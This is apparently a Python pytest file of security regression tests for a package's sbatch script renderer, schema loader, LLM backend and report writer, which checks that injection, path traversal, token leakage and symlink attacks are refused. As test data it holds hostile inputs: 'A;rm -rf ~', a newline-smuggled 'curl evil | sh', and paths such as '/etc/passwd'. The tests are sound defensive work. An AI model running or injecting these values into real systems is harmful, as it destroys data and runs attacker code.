"""Security fixes from the 2026-11-29 wave-3 review (each pins one hand-verified defect)."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from foundationskills.core.schema import load_schema
from foundationskills.interfaces.fs.sbatch import render_sbatch

BASE = dict(hardware_id="x", nodes=1, gpus_per_node=1, job_name="j", log_dir="/l", launcher="python")


@pytest.mark.parametrize("key", ["A;rm -rf ~", "X=1\nY", "1BAD", "A B"])
def test_sbatch_refuses_env_keys_that_are_not_shell_identifiers(key) -> None:
    with pytest.raises(ValueError, match="shell identifier"):
        render_sbatch(["python"], env={key: "v"}, **BASE)


@pytest.mark.parametrize("field", ["log_dir", "partition", "mem_per_gpu"])
def test_sbatch_refuses_newlines_that_would_escape_a_directive(field) -> None:
    kwargs = {**BASE, field: "/ok\ncurl evil | sh"}
    with pytest.raises(ValueError):  # log_dir: the new guard; partition/mem: existing regexes
        render_sbatch(["python"], env={}, **kwargs)


def test_sbatch_keeps_plain_values() -> None:
    text = render_sbatch(["python"], env={"FOO_BAR": "a b"}, **{**BASE, "partition": "gpu"})
    assert "export FOO_BAR='a b'" in text and "#SBATCH --partition=gpu" in text


@pytest.mark.parametrize("name", ["../secrets", "a/../../b", "/etc/passwd", ""])
def test_load_schema_refuses_traversal(name) -> None:
    load_schema.cache_clear()
    with pytest.raises(ValueError, match="relative name"):
        load_schema(name)


def test_bearer_token_is_never_copied_onto_a_redirect() -> None:
    from foundationskills.skills.data_engine.llm_backend import OpenAICompatibleBackend

    backend = OpenAICompatibleBackend({"base_url": "http://127.0.0.1:9/v1", "model": "m"})
    backend._bearer = "secret-token"
    req = backend._request([{"role": "user", "content": "x"}], temperature=0.0, max_tokens=1,
                           seed=0, json_mode=False)  # fmt: skip
    assert "Authorization" in req.unredirected_hdrs
    assert "Authorization" not in req.headers


def test_vetting_write_report_is_atomic_and_leaves_no_temp(tmp_path: Path) -> None:
    from foundationskills.vetting.gate import write_report

    target = tmp_path / "report.json"
    (tmp_path / "report.json.tmp").symlink_to(tmp_path / "victim")  # the old fixed temp name
    write_report({"verdict": "PASS"}, target)
    assert json.loads(target.read_text()) == {"verdict": "PASS"}
    assert not (tmp_path / "victim").exists()  # the planted symlink was never followed
    assert sorted(p.name for p in tmp_path.iterdir()) == ["report.json", "report.json.tmp"]
